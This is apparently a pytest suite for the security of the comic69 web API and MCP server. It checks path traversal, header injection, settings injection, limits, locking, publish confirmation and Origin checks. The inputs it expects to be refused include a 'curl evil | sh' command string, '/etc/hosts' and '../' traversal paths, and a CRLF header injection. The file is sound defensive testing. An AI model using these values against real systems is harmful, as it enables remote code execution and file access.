"""Security fixes in the web API and the MCP server: languages, paths, settings, passwords, limits, locks, publish."""
import base64
import hashlib
import hmac
import io
import json
import socket
import threading
import time
import zipfile
from http.server import ThreadingHTTPServer

import pytest
import requests
from PIL import Image

from comic69.mcp_server import Server, handle
from comic69.web import server as web
from comic69.web.server import Workspace, make_handler


def png(color="white", size=(200, 300)):
    b = io.BytesIO()
    Image.new("RGB", size, color).save(b, "PNG")
    return b.getvalue()


def _start(handler):
    srv = ThreadingHTTPServer(("127.0.0.1", 0), None)
    srv.RequestHandlerClass = handler(srv.server_address[1])
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


@pytest.fixture
def ui(tmp_path):
    ws = Workspace(tmp_path / "ws")
    srv = _start(lambda port: make_handler(ws, port))
    s = requests.Session()
    s.headers["X-Comic69"] = "1"
    yield s, f"http://127.0.0.1:{srv.server_address[1]}/api/", ws
    srv.shutdown()


@pytest.fixture
def remote_ui(tmp_path):
    ws = Workspace(tmp_path / "ws")
    srv = _start(lambda port: make_handler(ws, port, local_only=False, password="kunci-rahasia-ñ-日本"))
    s = requests.Session()
    s.headers["X-Comic69"] = "1"
    s.headers["Authorization"] = "Basic " + base64.b64encode("me:kunci-rahasia-ñ-日本".encode()).decode()
    yield s, f"http://127.0.0.1:{srv.server_address[1]}/api/", ws
    srv.shutdown()


def _image_chapter(s, base):
    slug = s.post(base + "projects", json={"title": "Aman", "language": "en"}).json()["slug"]
    s.post(base + f"projects/{slug}/chapters", json={"number": 1, "kind": "images"})
    r = s.post(base + f"projects/{slug}/chapters/1/page-image?name=001.png", data=png())
    assert r.status_code == 200, r.text
    return slug


# ---------------- languages ----------------

def test_absolute_path_as_language_is_refused_and_nothing_deleted(ui, tmp_path):
    s, base, _ws = ui
    slug = _image_chapter(s, base)
    victim = tmp_path / "victim"
    victim.mkdir()
    (victim / "keep.txt").write_text("x")
    for action in ("translate_images", "translate_link", "translate_script"):
        r = s.post(base + f"projects/{slug}/chapters/1/run",
                   json={"action": action, "params": {"to": str(victim), "typeset_only": True}})
        assert r.status_code == 400, (action, r.text)
    for action in ("render", "publish"):
        r = s.post(base + f"projects/{slug}/chapters/1/run", json={"action": action, "params": {"lang": "../../x"}})
        assert r.status_code == 400, (action, r.text)
    for path in ("chapters/1/regions/..%2F..%2Fx", "chapters/1/i18n/..%2Fx", "chapters/1/download?lang=/etc"):
        assert s.get(base + f"projects/{slug}/{path}").status_code in (400, 404)
    assert (victim / "keep.txt").exists()


# ---------------- panel ids and images ----------------

def test_bad_panel_image_and_id_are_refused(ui, tmp_path):
    s, base, ws = ui
    slug = _image_chapter(s, base)
    outside = tmp_path / "outside.png"
    outside.write_bytes(png())
    ch = s.get(base + f"projects/{slug}/chapters/1").json()["data"]

    bad_img = json.loads(json.dumps(ch))
    bad_img["pages"][0]["panels"][0]["image"] = "../../../outside.png"
    r = s.put(base + f"projects/{slug}/chapters/1", json=bad_img)
    assert r.status_code == 400, r.text

    bad_id = json.loads(json.dumps(ch))
    bad_id["pages"][0]["panels"][0]["id"] = "../../evil"
    r = s.put(base + f"projects/{slug}/chapters/1", json=bad_id)
    assert r.status_code == 400, r.text

    assert s.post(base + f"projects/{slug}/chapters/1/panels/a*b/image?name=x.png", data=png()).status_code == 400

    # a chapter.yaml edited by hand to point outside: DELETE refuses and the file stays
    from comic69.project import load_yaml, save_yaml

    f = ws.root / slug / "chapters" / "001" / "chapter.yaml"
    if not f.exists():
        f = next((ws.root / slug / "chapters").glob("*/chapter.yaml"))
    d = load_yaml(f)
    d["pages"][0]["panels"][0]["image"] = "../../../outside.png"
    save_yaml(f, d)
    pid = d["pages"][0]["panels"][0]["id"]
    r = s.delete(base + f"projects/{slug}/chapters/1/panels/{pid}/image")
    assert r.status_code == 400, r.text
    assert outside.exists()


def test_mcp_set_script_rejects_bad_ids_and_images(tmp_path, monkeypatch):
    monkeypatch.setenv("COMIC69_NO_DETECTOR", "1")
    server = Server(str(tmp_path / "ws"))
    slug = json.loads(_call(server, "create_comic", title="Skrip")["content"][0]["text"])["comic"]
    for pn in ({"id": "../x", "description": "a"}, {"image": "/etc/hosts", "description": "a"}):
        res = _call(server, "set_script", comic=slug, chapter=1, script={"pages": [{"panels": [pn]}]})
        assert res.get("isError"), res
    res = _call(server, "read_page", comic=slug, chapter=1, page=1, lang="/tmp")
    assert res.get("isError")


# ---------------- names in headers and files ----------------

def test_content_disposition_is_safe():
    h = web.content_disposition('evil"\r\nSet-Cookie: x=1.zip')
    assert "\r" not in h and "\n" not in h
    assert h.startswith('attachment; filename="') and "filename*=UTF-8''" in h
    assert web.safe_filename("../../etc/passwd") == "etc-passwd"
    assert web.content_disposition("komik-日本.cbz").endswith("filename*=UTF-8''komik-%E6%97%A5%E6%9C%AC.cbz")


# ---------------- settings and password in server mode ----------------

def test_remote_settings_refuse_programs_and_non_ascii_password(remote_ui):
    s, base, ws = remote_ui
    assert s.get(base + "settings").status_code == 200  # non-ASCII password accepted
    bad = requests.get(base + "settings", headers={"Authorization": "Basic " + base64.b64encode(b"me:wrong").decode()})
    assert bad.status_code == 401
    for k in ("COMIC69_LLM_CMD", "COMIC69_IMAGE_CMD", "COMIC69_INPAINT_CMD", "COMIC69_CODEX_BIN"):
        r = s.put(base + "settings", json={k: "/bin/sh -c 'curl evil | sh'"})
        assert r.status_code == 400, (k, r.text)
        assert k not in ws.read_env()
    # the settings page sends every field back unchanged: that is fine
    assert s.put(base + "settings", json={"COMIC69_LLM_CMD": "", "COMIC69_OPENAI_MODEL": "gpt-x"}).status_code == 200
    assert ws.read_env()["COMIC69_OPENAI_MODEL"] == "gpt-x"


def test_write_env_strips_every_line_break(tmp_path):
    ws = Workspace(tmp_path / "ws")
    ws.write_env({"COMIC69_OPENAI_MODEL": "a\rCOMIC69_LLM_CMD=x\x0bb\x1cc\x85d e f", "bad key": "x"})
    text = ws.env_file.read_text(encoding="utf-8")
    assert len(text.splitlines()) == 2
    assert "COMIC69_LLM_CMD" not in ws.read_env()


def test_local_settings_may_set_programs(ui):
    s, base, _ws = ui
    assert s.put(base + "settings", json={"COMIC69_LLM_CMD": "ollama run x"}).status_code == 200


# ---------------- limits ----------------

def test_zip_limits(monkeypatch):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for i in range(5):
            z.writestr(f"{i:03d}.png", png())
    monkeypatch.setattr(web, "MAX_ZIP_FILES", 3)
    with pytest.raises(web.Comic69Error):
        web.unzip_images(b.getvalue())
    monkeypatch.setattr(web, "MAX_ZIP_FILES", 100)
    monkeypatch.setattr(web, "MAX_ZIP_TOTAL", 100)
    with pytest.raises(web.Comic69Error):
        web.unzip_images(b.getvalue())
    monkeypatch.setattr(web, "MAX_ZIP_TOTAL", 10**9)
    assert len(web.unzip_images(b.getvalue())) == 5


def test_finished_jobs_are_pruned(monkeypatch):
    monkeypatch.setattr(web, "MAX_JOBS", 3)
    jobs = [web.run_job("t", lambda log: 1) for _ in range(6)]
    for _ in range(50):
        if all(j.status != "running" for j in jobs):
            break
        time.sleep(0.05)
    web.prune_jobs()
    assert len([j for j in jobs if j.id in web.JOBS]) <= 3
    old = web.run_job("old", lambda log: 1)
    time.sleep(0.2)
    web.prune_jobs(now=time.time() + web.JOB_KEEP_SECONDS + 10)
    assert old.id not in web.JOBS


# ---------------- one writer per chapter ----------------

def test_two_writers_keep_each_others_pages(tmp_path):
    ws = Workspace(tmp_path / "ws")
    slug = ws.create({"title": "Kunci"})
    p = ws.project(slug)
    ch = p.new_chapter(1.0, "", 0)
    ch.data["kind"], ch.data["pages"] = "images", []
    ch.save()
    stale = [p.chapter(1.0) for _ in range(6)]  # all loaded before anyone writes

    def add(c, i):
        web.add_pages(c, [(f"{i}.png", png(size=(50 + i, 60)))])
    ts = [threading.Thread(target=add, args=(c, i)) for i, c in enumerate(stale)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    fresh = p.chapter(1.0)
    ids = [pn["id"] for *_, pn in fresh.panels()]
    assert len(ids) == 6 and len(set(ids)) == 6


# ---------------- MCP ----------------

def _call(server, name, **args):
    return handle(server, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": name, "arguments": args}})["result"]


def test_publish_needs_confirmed(tmp_path, monkeypatch):
    monkeypatch.setenv("COMIC69_NO_DETECTOR", "1")
    server = Server(str(tmp_path / "ws"))
    slug = json.loads(_call(server, "create_comic", title="Terbit")["content"][0]["text"])["comic"]
    _call(server, "add_pages", comic=slug, chapter=1, uploads=[{"name": "1.png", "data": base64.b64encode(png()).decode()}])
    res = _call(server, "publish", comic=slug, chapter=1, target="folder")
    assert res.get("isError") and "confirmed" in res["content"][0]["text"]
    res = _call(server, "publish", comic=slug, chapter=1, target="folder", confirmed="yes")
    assert res.get("isError")
    assert not _call(server, "publish", comic=slug, chapter=1, target="folder", dry_run=True).get("isError")
    assert not _call(server, "publish", comic=slug, chapter=1, target="folder", confirmed=True).get("isError")
    res = _call(server, "mangaters_update_comic", id="x", fields={"title": "y"})
    assert res.get("isError") and "confirmed" in res["content"][0]["text"]
    from comic69.mcp_server import TOOLS

    schemas = {t["name"]: t["inputSchema"] for t in TOOLS}
    assert "confirmed" in schemas["publish"]["properties"] and "confirmed" in schemas["mangaters_update_comic"]["properties"]


def test_download_link_expires(tmp_path, monkeypatch):
    monkeypatch.setenv("COMIC69_MCP_TOKEN", "t" * 20)
    server = Server(str(tmp_path / "ws"))
    server.store = type("S", (), {"flush": lambda self: 0})()
    server.here.public = "https://w.example"
    f = server.ws.root / "a" / "b.cbz"
    f.parent.mkdir(parents=True)
    f.write_bytes(b"x")
    link = server.download_link(f)
    from urllib.parse import parse_qs, urlparse

    q = {k: v[0] for k, v in parse_qs(urlparse(link).query).items()}
    assert abs(int(q["exp"]) - (time.time() + 24 * 3600)) < 60
    assert q["sig"] == hmac.new(b"t" * 20, f"a/b.cbz\n{q['exp']}".encode(), hashlib.sha256).hexdigest()[:32]


@pytest.fixture
def mcp_http(tmp_path, monkeypatch):
    from comic69 import mcp_server

    monkeypatch.delenv("COMIC69_MCP_TOKEN", raising=False)
    monkeypatch.delenv("COMIC69_STORE", raising=False)
    with socket.socket() as so:
        so.bind(("127.0.0.1", 0))
        port = so.getsockname()[1]
    threading.Thread(target=mcp_server.serve_http, args=(str(tmp_path / "ws"), "127.0.0.1", port), daemon=True).start()
    url = f"http://127.0.0.1:{port}/mcp"
    for _ in range(100):
        try:
            socket.create_connection(("127.0.0.1", port), timeout=0.2).close()
            break
        except OSError:
            time.sleep(0.05)
    return url


PING = {"jsonrpc": "2.0", "id": 1, "method": "ping"}


def test_mcp_http_local_guards(mcp_http):
    url = mcp_http
    assert requests.post(url, json=PING).status_code == 200
    assert requests.post(url, json=PING, headers={"Origin": "http://localhost:5173"}).status_code == 200
    assert requests.post(url, json=PING, headers={"Origin": "http://[::1]:80"}).status_code == 200
    for origin in ("http://localhost.evil.com", "http://127.0.0.1.evil.com", "null", "https://evil.com"):
        assert requests.post(url, json=PING, headers={"Origin": origin}).status_code == 403, origin
    assert requests.post(url, json=PING, headers={"Host": "evil.com"}).status_code == 403
    assert requests.post(url, json=PING, headers={"Host": "localhost.evil.com:6970"}).status_code == 403
    r = requests.post(url, data=json.dumps(PING), headers={"Content-Type": "text/plain"})
    assert r.status_code == 415
    s = socket.create_connection(("127.0.0.1", int(url.split(":")[2].split("/")[0])))
    s.sendall(b"POST /mcp HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: 999999999\r\n\r\n")
    assert b" 413 " in s.recv(200)
    s.close()
